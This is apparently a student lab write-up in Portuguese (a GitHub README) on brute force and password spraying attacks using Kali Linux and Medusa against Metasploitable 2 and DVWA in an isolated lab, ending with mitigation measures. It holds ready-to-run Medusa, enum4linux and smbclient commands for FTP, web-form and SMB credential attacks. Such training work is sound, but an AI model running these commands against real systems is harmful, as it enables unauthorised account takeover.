# dio-lab-brute-force-medusa
# 🔐 Simulação de Ataques de Força Bruta com Kali Linux e Medusa

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white)
![Security](https://img.shields.io/badge/Cybersecurity-Pentest_Lab-red?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Concluído-brightgreen?style=for-the-badge)

> **⚠️ Aviso Legal:** Projeto desenvolvido exclusivamente para fins educacionais em ambiente virtualizado e isolado. Nunca execute essas técnicas contra sistemas sem autorização prévia e explícita.

---

## 📋 Sobre o Projeto

Laboratório prático de segurança ofensiva e defensiva focado em ataques de quebra de credenciais (**Brute Force** e **Password Spraying**) utilizando **Kali Linux** e **Medusa** contra ambientes vulneráveis (**Metasploitable 2** e **DVWA**), desenvolvido como desafio de projeto da **DIO (Digital Innovation One)**.

### 🎯 Objetivos Alcançados
* Configuração de rede interna isolada (*Host-Only Network*) no VirtualBox.
* Enumeração de serviços e usuários com **Nmap** e **Enum4linux**.
* Execução de ataques automatizados contra **FTP**, **Formulários Web (DVWA)** e **SMB**.
* Validação de acessos e definição de medidas de *hardening* e mitigação.

---

## 🏗️ Arquitetura do Laboratório

| Máquina Virtual | Sistema Operacional | Papel no Lab | IP (Exemplo) |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Auditoria, Enumeração e Ataque | `192.168.56.101` |
| **Alvo (Target)** | Metasploitable 2 | Servidor Vulnerável (FTP, Web, SMB) | `192.168.56.102` |

---

## 🔍 Fase 1: Reconhecimento e Enumeração

Mapeamento das portas e serviços ativos no alvo com **Nmap**:

```bash
nmap -sV -sC -p 21,80,139,445 192.168.56.102
```

* **21/TCP:** `vsftpd 2.3.4` (FTP)
* **80/TCP:** `Apache httpd` hospedando o **DVWA**
* **139/445/TCP:** `Samba smbd` (SMB)

---

## ⚔️ Fase 2: Execução dos Ataques

As *wordlists* utilizadas estão disponíveis na pasta [`/wordlists`](./wordlists).

### 1. Força Bruta em FTP
Testa pares de usuário e senha contra o serviço FTP:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

* **Parâmetros:** `-h` (alvo), `-U` (lista de usuários), `-P` (lista de senhas), `-M` (módulo FTP), `-t` (*threads*).
* **Validação de acesso:**

```bash
ftp 192.168.56.102
```

### 2. Força Bruta em Formulário Web (DVWA)
Automatiza tentativas de login na interface web do DVWA (nível *Low*):

```bash
medusa -h 192.168.56.102 \
  -U wordlists/users.txt \
  -P wordlists/passwords.txt \
  -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:"username=^USER^&password=^PASS^&Login=Login" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:post
```

* **Funcionamento:** O Medusa substitui `^USER^` e `^PASS^` pelos itens das *wordlists* e valida o login quando a mensagem `"Login failed"` deixa de aparecer na resposta HTTP.

### 3. Enumeração e Password Spraying em SMB
Testa uma senha comum contra vários usuários válidos para evitar bloqueio de conta (*Account Lockout*):

```bash
# 1. Enumerar usuários via SMB
enum4linux -U 192.168.56.102

# 2. Executar Password Spraying
medusa -h 192.168.56.102 -U wordlists/users.txt -p "123456" -M smbnt -t 2

# 3. Validar acesso aos compartilhamentos
smbclient -L //192.168.56.102 -U msfadmin
```

---

## 🛡️ Fase 3: Medidas de Mitigação

| Vetor | Contramedidas Recomendadas |
| :--- | :--- |
| **Autenticação** | Habilitar **MFA/2FA**, exigir senhas fortes (12+ caracteres) e configurar **Account Lockout** com *rate limiting*. |
| **FTP** | Migrar para **SFTP** ou **FTPS** e desabilitar login anônimo (`anonymous_enable=NO`). |
| **Aplicações Web** | Implementar **CAPTCHA**, proteger rotas com **WAF** e exibir mensagens de erro genéricas no login. |
| **SMB** | Desativar **SMBv1** e *Null Sessions*, restringindo as portas `139` e `445` via firewall. |
| **Monitoramento** | Centralizar logs em **SIEM** e bloquear IPs maliciosos automaticamente com **Fail2Ban** ou **CrowdSec**. |

---

## 📚 Referências
* [Kali Linux Documentation](https://www.kali.org/docs/)
* [Medusa Parallel Network Login Auditor](https://github.com/jmk-foofus/medusa)
* [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
* [DVWA - Damn Vulnerable Web Application](https://github.com/digininja/DVWA)

---

## 👨‍💻 Autor
Desenvolvido por **Carlos Alves** — [@carlos1alv](https://github.com/carlos1alv)
